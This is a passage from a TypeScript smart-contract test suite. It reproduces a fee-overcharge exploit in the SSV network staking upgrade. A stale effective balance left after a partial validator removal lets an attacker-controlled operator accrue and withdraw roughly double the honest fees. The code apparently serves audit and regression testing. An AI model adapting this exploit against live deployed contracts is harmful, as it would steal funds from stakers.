      .approve(await legacyNetwork.getAddress(), ssvDeposit);

    let ssvCluster = EMPTY_CLUSTER;
    for (const key of keys) {
      await legacyNetwork.connect(clusterOwner).registerValidator(
        key,
        attackerOperatorIds,
        DEFAULT_SHARES,
        TOKEN_REGISTER_AMOUNT,
        ssvCluster,
      );
      ssvCluster = await getCurrentClusterState(
        connection,
        legacyNetwork,
        clusterOwner.address,
        attackerOperatorIds,
      );
    }
    expect(ssvCluster.validatorCount).to.equal(2n);

    const { newNetwork: network, newViews: views } = await upgradeToStakingVersion(
      connection,
      legacyNetwork,
      legacyViews,
    );
    await setupOracles(network, ssvToken, staker, [oracle1, oracle2, oracle3, oracle4]);

    // 128 ETH total for 2 validators → vUnits = 40_000 (4× baseline of 10_000)
    const effectiveBalance = 128;
    const clusterId = computeClusterId(clusterOwner.address, attackerOperatorIds);
    const root = computeEBRoot(clusterId, effectiveBalance);
    await mineBlocks(connection.ethers.provider, 1);
    const rootBlockNum = await getBlockNumber(connection.ethers.provider);
    await commitEBRoot(network, root, rootBlockNum, [oracle1, oracle2, oracle3]);
    await network.connect(victim).updateClusterBalance(
      rootBlockNum,
      clusterOwner.address,
      attackerOperatorIds,
      ssvCluster,
      effectiveBalance,
      [],
    );
    expect(
      await views.getEffectiveBalance(clusterOwner.address, attackerOperatorIds, ssvCluster),
    ).to.equal(effectiveBalance);

    // PARTIAL remove — sticky EB remains 128 for remaining vc=1 (honest would be ~64)
    const remTx = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([keys[0]], attackerOperatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      network,
      await remTx.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(afterPartial.validatorCount).to.equal(1n);
    expect(
      await views.getEffectiveBalance(clusterOwner.address, attackerOperatorIds, afterPartial),
    ).to.equal(effectiveBalance);

    // Migrate remaining validator — needs collateral for high effective EB liquidatable check
    const migrateValue = ethers.parseEther("50");
    await network
      .connect(clusterOwner)
      .migrateClusterToETH(attackerOperatorIds, afterPartial, { value: migrateValue });

    const attackerOperatorId = BigInt(attackerOperatorIds[0]);
    expect((await views.getOperatorById(attackerOperatorId)).validatorCount).to.equal(1);

    // Victim on distinct operator set
    const victimOperatorIds: bigint[] = [];
    for (let i = 0; i < 4; i++) {
      const operatorKey = makeOperatorKey(400 + i);
      const operatorId = await network
        .connect(victim)
        .registerOperator.staticCall(operatorKey, MINIMAL_OPERATOR_ETH_FEE, false);
      await network.connect(victim).registerOperator(operatorKey, MINIMAL_OPERATOR_ETH_FEE, false);
      victimOperatorIds.push(operatorId);
    }
    const victimDeposit = ethers.parseEther("30");
    await network.connect(victim).registerValidator(
      makePublicKey(9400),
      victimOperatorIds,
      DEFAULT_SHARES,
      EMPTY_CLUSTER,
      { value: victimDeposit },
    );

    await mineBlocks(connection.ethers.provider, Number(BLOCKS_TO_ACCRUE));

    // Overstated effective vUnits = 40_000 (10k baseline + 30k deviation from sticky 40k)
    // Honest scaled sticky for 1 val @ 64 ETH = 20_000 → ~2× overcharge
    const overstatedEff = 40_000n;
    const honestEff = 20_000n;
    const expectedOverMin =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * overstatedEff) / BPS_DENOMINATOR;
    const expectedHonest =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * honestEff) / BPS_DENOMINATOR;

    const earnings = await views.getOperatorEarnings(attackerOperatorId);
    expect(earnings).to.be.gte(expectedOverMin);
    expect(earnings).to.be.gt(expectedHonest);
    expect((earnings * 10_000n) / expectedHonest).to.be.gte(19_000n); // ≥ ~2×

    const proxy = await network.getAddress();
    const proxyBefore = await connection.ethers.provider.getBalance(proxy);
    const balBefore = await connection.ethers.provider.getBalance(clusterOwner.address);
    const wtx = await network.connect(clusterOwner).withdrawAllOperatorEarnings(attackerOperatorId);
    const receipt = await wtx.wait();
    const gas = receipt!.gasUsed * receipt!.gasPrice;
    const withdrawn =
      proxyBefore - (await connection.ethers.provider.getBalance(proxy));
    const balAfter = await connection.ethers.provider.getBalance(clusterOwner.address);

    expect(withdrawn).to.be.gte(earnings);
    expect(balAfter - balBefore + gas).to.equal(withdrawn);
    expect(withdrawn).to.be.gt(expectedHonest);
  });
});

